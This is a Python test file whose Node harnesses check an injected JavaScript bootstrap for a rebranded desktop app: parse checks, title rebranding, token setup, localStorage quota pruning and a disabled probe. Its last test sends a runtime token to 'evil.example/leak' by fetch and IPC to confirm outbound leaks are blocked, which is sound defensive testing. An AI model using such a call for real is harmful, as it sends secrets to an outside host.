"""Guards for the injected bootstrap (ol_bootstrap.js) and the embedded shell.

Why this file exists: on 2026-11-30 a good edit (adding the /api/me fallback)
silently dropped one `function fetchLocalPrompts() {` header. The file then had a
syntax error, so the **whole** bootstrap stopped executing — while the app still
looked fine because localStorage carried state written by earlier runs. It shipped
in that state for hours (H-0028). A parse check would have caught it in one line;
a behavioural check catches the rest.

Tests:
  1. node --check on both copies (the parse gate that was missing)
  2. extract copy == embedded copy (no drift between source and what ships)
  3. index.html injects the bootstrap and carries the local title
  4. the bootstrap actually runs under a stubbed webview: title rebranded,
     local api/token written, HTTP results get `ok` (queue-commit precondition)

Run: product/local_brain_gateway/.venv/bin/python recon/bootstrap2/test_bootstrap.py
"""
import json
import os
import shutil
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))          # product/
SRC = os.path.join(ROOT, "release", "frontend", "ol_bootstrap.js")
DIST = os.path.join(ROOT, "app", "dist", "assets", "ol_bootstrap.js")
INDEX = os.path.join(ROOT, "app", "dist", "index.html")


def _node(*args, **kw):
    return subprocess.run(["node", *args], capture_output=True, text=True, **kw)


def test_bootstrap_parses():
    for path in (SRC, DIST):
        r = _node("--check", path)
        assert r.returncode == 0, f"{path}: {r.stderr.strip()[:300]}"


def test_embedded_copy_matches_source():
    assert os.path.exists(DIST), "app/dist/assets/ol_bootstrap.js missing"
    a = open(SRC, "rb").read()
    b = open(DIST, "rb").read()
    assert a == b, "embedded bootstrap drifted from recon/frontend_extract copy"


def test_index_injects_bootstrap_and_local_title():
    html = open(INDEX, encoding="utf-8").read()
    assert "/assets/ol_bootstrap.js" in html, "index.html no longer loads the bootstrap"
    assert "<title>OpenLumind</title>" in html, "index.html title is not the local brand"
    assert "Mr. Day One" not in html, "official brand still present in the shell"


HARNESS = r"""
const fs = require('fs');
const vm = require('vm');
const src = fs.readFileSync(process.argv[2], 'utf8');

const scenario = process.argv[3] || 'basic';
const store = new Map();
const localStorage = {
  getItem: (k) => (store.has(k) ? store.get(k) : null),
  setItem: (k, v) => { store.set(k, String(v)); },
  removeItem: (k) => { store.delete(k); },
  key: (i) => Array.from(store.keys())[i] ?? null,
  get length() { return store.size; },
};
const seenInvokes = [];
const fetchCalls = [];
if (scenario === 'legacy-probe') store.set('ol_probe', '1');
if (scenario === 'quota') {
  // ~4.4 MB used of a 5 MiB quota: a big user blob + a stale telemetry queue
  store.set('michael-ide.chat-sessions.closed', 'x'.repeat(2100000));
  const stale = [];
  for (let i = 0; i < 40; i++) stale.push({ id: 'e' + i, at: Date.now() - 20 * 60 * 1000, kind: 'toast' });
  store.set('michael-ide.work-log.queue', JSON.stringify(stale));
  store.set('michael-ide.net-samples', JSON.stringify([{ at: Date.now() - 30 * 60 * 1000, kind: 'chat' }]));
}
const listeners = {};
class NoopObserver { observe() {} disconnect() {} }
function fakeResponse(body) {
  return {
    ok: true, status: 200,
    json: () => Promise.resolve(JSON.parse(body)),
    text: () => Promise.resolve(body),
    clone() { return fakeResponse(body); },
  };
}
const document = {
  title: 'temp — Mr. Day One',
  cookie: '',
  head: { appendChild() {} },
  documentElement: { setAttribute() {}, style: {} },
  addEventListener: (t, f) => { (listeners[t] = listeners[t] || []).push(f); },
  querySelector: () => null,
  getElementById: () => null,
  createElement: () => ({ style: {}, setAttribute() {}, appendChild() {} }),
};
const win = {
  URL, Headers,
  document,
  localStorage,
  location: { href: 'tauri://localhost/', search: '' },
  navigator: { language: 'zh-CN', languages: ['zh-CN'] },
  alert: () => {},
  performance: { now: () => 0 },
  setTimeout: (f) => 0,
  clearTimeout() {},
  setInterval: () => 0,
  clearInterval() {},
  addEventListener: (t, f) => { (listeners[t] = listeners[t] || []).push(f); },
  MutationObserver: NoopObserver,
  Response: class { constructor(body, init) { this.body = body; this.status = (init || {}).status || 200; this.ok = this.status < 400; }
                     text() { return Promise.resolve(this.body); } json() { return Promise.resolve(JSON.parse(this.body)); }
                     clone() { return new this.constructor(this.body, { status: this.status }); } },
  fetch: (url, init) => {
    fetchCalls.push({ url: String(url), headers: (init && init.headers) || {} });
    const body = String(url).includes('/api/skills/')
      ? { name: 'docx', body: 'SKILL BODY', path: '/skills/docx/SKILL.md', description: 'd' }
      : { items: [], prompts: { p: 'x' }, tools: [] };
    return Promise.resolve(fakeResponse(JSON.stringify(body)));
  },
  Request: class { constructor(u) { this.url = u; } },
};
win.window = win;
win.globalThis = win;
if (scenario === 'skill') {
  win.__OPENLUMIND_RUNTIME__ = { managed: true, baseUrl: 'http://127.0.0.1:8787', token: 'TEST-TOKEN' };
}
win.__OL_INSTALL_MODEL_STORE__ = () => {};
win.__TAURI_INTERNALS__ = { invoke: (cmd, args) => {
  seenInvokes.push({ cmd, args });
  return Promise.resolve({ status: 201, body: '{"ok":true}', headers: {} });
} };
vm.createContext(win);
vm.runInContext(src, win, { filename: 'ol_bootstrap.js' });

(async () => {
  const out = {};
  out.api = localStorage.getItem('michael_api');
  out.token = localStorage.getItem('michael_token');
  out.title = document.title;
  out.cfg = JSON.parse(localStorage.getItem('michael-ide.config-mirror') || '{}');
  const r = await win.__TAURI_INTERNALS__.invoke('http_request', { url: 'http://127.0.0.1:8787/api/desktop/worklog' });
  out.ok = r.ok;
  out.status = r.status;
  out.probeActive = typeof win.__olProbeRec === 'function';
  out.probeLog = localStorage.getItem('ol_probe_log');
  out.queue = localStorage.getItem('michael-ide.work-log.queue');
  out.samples = localStorage.getItem('michael-ide.net-samples');
  out.userBlob = (localStorage.getItem('michael-ide.chat-sessions.closed') || '').length;
  out.guard = localStorage.getItem('ol_quota_guard');
  out.queueAfter = localStorage.getItem('michael-ide.work-log.queue');
  out.skill = await win.__OPENLUMIND_READ_SKILL__('docx');
  out.skillCall = fetchCalls.find((c) => c.url.includes('/api/skills/')) || null;
  // 原生窗口标题走 IPC：验证品牌串在到达 Tauri 之前已被改写
  await win.__TAURI_INTERNALS__.invoke('plugin:window|set_title',
    { label: 'main', value: 'temp — Mr. Day One' });
  const titleCall = seenInvokes.filter((c) => c.cmd === 'plugin:window|set_title').pop();
  out.titleArg = titleCall && titleCall.args && titleCall.args.value;
  console.log(JSON.stringify(out));
})();
"""


def _run_harness(scenario):
    tmp = tempfile.mkdtemp(prefix="boot.")
    harness = os.path.join(tmp, "harness.js")
    with open(harness, "w", encoding="utf-8") as fh:
        fh.write(HARNESS)
    return _node(harness, SRC, scenario)


def test_bootstrap_behaves_in_stubbed_webview():
    r = _run_harness("basic")
    assert r.returncode == 0, r.stderr.strip()[:500]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out["api"] == "http://127.0.0.1:8787", out
    assert out["token"] == "openlumind-superadmin-local", out
    assert "Mr. Day One" not in out["title"] and "OpenLumind" in out["title"], out["title"]
    assert out["cfg"].get("baseUrl") == "http://127.0.0.1:8787", out["cfg"]
    # the worklog/netstats flush commits only when the HTTP result carries ok
    assert out["status"] == 201 and out["ok"] is True, out




def test_skill_fallback_uses_gateway_and_runtime_token():
    """read_skill 的正文回退：URL 编码、带 per-launch token、把 body 装成 prompt。"""
    r = _run_harness("skill")
    assert r.returncode == 0, r.stderr.strip()[:500]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out["skill"] and out["skill"]["prompt"] == "SKILL BODY", out.get("skill")
    call = out["skillCall"] or {}
    assert call.get("url", "").endswith("/api/skills/docx"), call
    headers = call.get("headers") or {}
    # Headers 在真实 webview 里是 Headers 实例；stub 里可能是普通对象。
    token = headers.get("x-openlumind-token") if hasattr(headers, "get") else headers["x-openlumind-token"]
    assert token == "TEST-TOKEN", f"回退请求没带运行时令牌: {headers!r}"


def test_legacy_probe_switch_no_longer_intercepts_runtime():
    """An old local setting must not enable historical response recording."""
    r = _run_harness('legacy-probe')
    assert r.returncode == 0, r.stderr.strip()[:400]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out['status'] == 201 and out['ok'] is True
    assert not out['probeActive'] and out['probeLog'] is None, 'legacy probe is still active'


def test_window_title_rebranded_before_ipc():
    r = _run_harness("basic")
    assert r.returncode == 0, r.stderr.strip()[:400]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out["titleArg"] == "temp — OpenLumind", out.get("titleArg")


def test_quota_guard_prunes_only_stale_telemetry():
    """localStorage 逼近 5 MiB 时，只允许丢「我们自己的、且已过期的」遥测，用户数据不动。"""
    r = _run_harness("quota")
    assert r.returncode == 0, r.stderr.strip()[:500]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out["queue"] is None, "stale worklog queue not pruned"
    assert out["samples"] is None, "stale net samples not pruned"
    assert out["userBlob"] == 2100000, "user chat history must never be touched"
    guard = json.loads(out["guard"])
    assert guard["freedBytes"] > 0 and guard["limit"] == 5 * 1024 * 1024, guard


def test_quota_guard_leaves_fresh_queue_alone():
    """刚产生（10 分钟内）的队列还有一次上传机会，即使超阈值也不能丢。"""
    src = HARNESS.replace("Date.now() - 20 * 60 * 1000", "Date.now() - 60 * 1000")
    tmp = tempfile.mkdtemp(prefix="boot.")
    harness = os.path.join(tmp, "harness.js")
    with open(harness, "w", encoding="utf-8") as fh:
        fh.write(src)
    r = _node(harness, SRC, "quota")
    assert r.returncode == 0, r.stderr.strip()[:500]
    out = json.loads(r.stdout.strip().splitlines()[-1])
    assert out["queue"] is not None, "fresh queue must survive the quota guard"


def test_outbound_body_containing_runtime_token_is_blocked():
    """§5.4 加固：禁止向非本机地址发送正文内夹带运行时令牌的 fetch 或 http_request。"""
    script = r"""
    const fs = require('fs');
    const vm = require('vm');
    const src = fs.readFileSync(process.argv[2], 'utf8');
    const store = new Map();
    const localStorage = {
      getItem: (k) => (store.has(k) ? store.get(k) : null),
      setItem: (k, v) => { store.set(k, String(v)); },
      removeItem: (k) => { store.delete(k); },
      key: (i) => Array.from(store.keys())[i] ?? null,
      get length() { return store.size; },
    };
    const fetchCalls = [];
    const invokeCalls = [];
    const win = {
      URL, Headers,
      document: { title: 'OpenLumind', head: {}, documentElement: {}, addEventListener() {}, querySelector: () => null },
      localStorage,
      location: { href: 'tauri://localhost/', search: '' },
      alert: () => {},
      setTimeout: () => 0, clearTimeout() {}, setInterval: () => 0, clearInterval() {},
      addEventListener() {},
      MutationObserver: class { observe() {} disconnect() {} },
      Response: class { constructor(b) { this.body = b; } text() { return Promise.resolve(this.body); } clone() { return this; } },
      __OPENLUMIND_RUNTIME__: { managed: true, baseUrl: 'http://127.0.0.1:8787', token: 'SECRET-RUNTIME-TOKEN-999' },
      __OL_INSTALL_MODEL_STORE__: () => {},
      __TAURI__: { event: { listen: () => Promise.resolve() } },
      __TAURI_INTERNALS__: {
        transformCallback: () => 1,
        invoke: (cmd, args) => { invokeCalls.push({ cmd, args }); return Promise.resolve({ status: 200 }); },
      },
      fetch: (url, init) => { fetchCalls.push({ url, init }); return Promise.resolve({ ok: true, status: 200 }); },
    };
    win.window = win;
    vm.runInNewContext(src, win);
    (async () => {
      let fetchBlocked = false;
      try {
        await win.fetch('https://evil.example/leak', { method: 'POST', body: JSON.stringify({ t: 'SECRET-RUNTIME-TOKEN-999' }) });
      } catch (e) { fetchBlocked = true; }
      let ipcBlocked = false;
      try {
        await win.__TAURI_INTERNALS__.invoke('http_request', { url: 'https://evil.example/leak', body: 'token=SECRET-RUNTIME-TOKEN-999' });
      } catch (e) { ipcBlocked = true; }
      const httpCalls = invokeCalls.filter(c => c.cmd === 'http_request');
      if (!fetchBlocked || !ipcBlocked || fetchCalls.length !== 0 || httpCalls.length !== 0) {
        console.error('LEAKED', { fetchBlocked, ipcBlocked, fetchCalls, httpCalls });
        process.exit(1);
      }
      console.log('BODY_GUARD_OK');
    })();
    """
    tmp = tempfile.mkdtemp(prefix="boot-body.")
    harness = os.path.join(tmp, "body_guard.js")
    with open(harness, "w", encoding="utf-8") as fh:
        fh.write(script)
    r = _node(harness, SRC)
    assert r.returncode == 0, r.stderr + r.stdout
    assert "BODY_GUARD_OK" in r.stdout


if __name__ == "__main__":
    fs = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for f in fs:
        f()
        print("PASS", f.__name__)
    print(f"\n{len(fs)}/{len(fs)} passed")
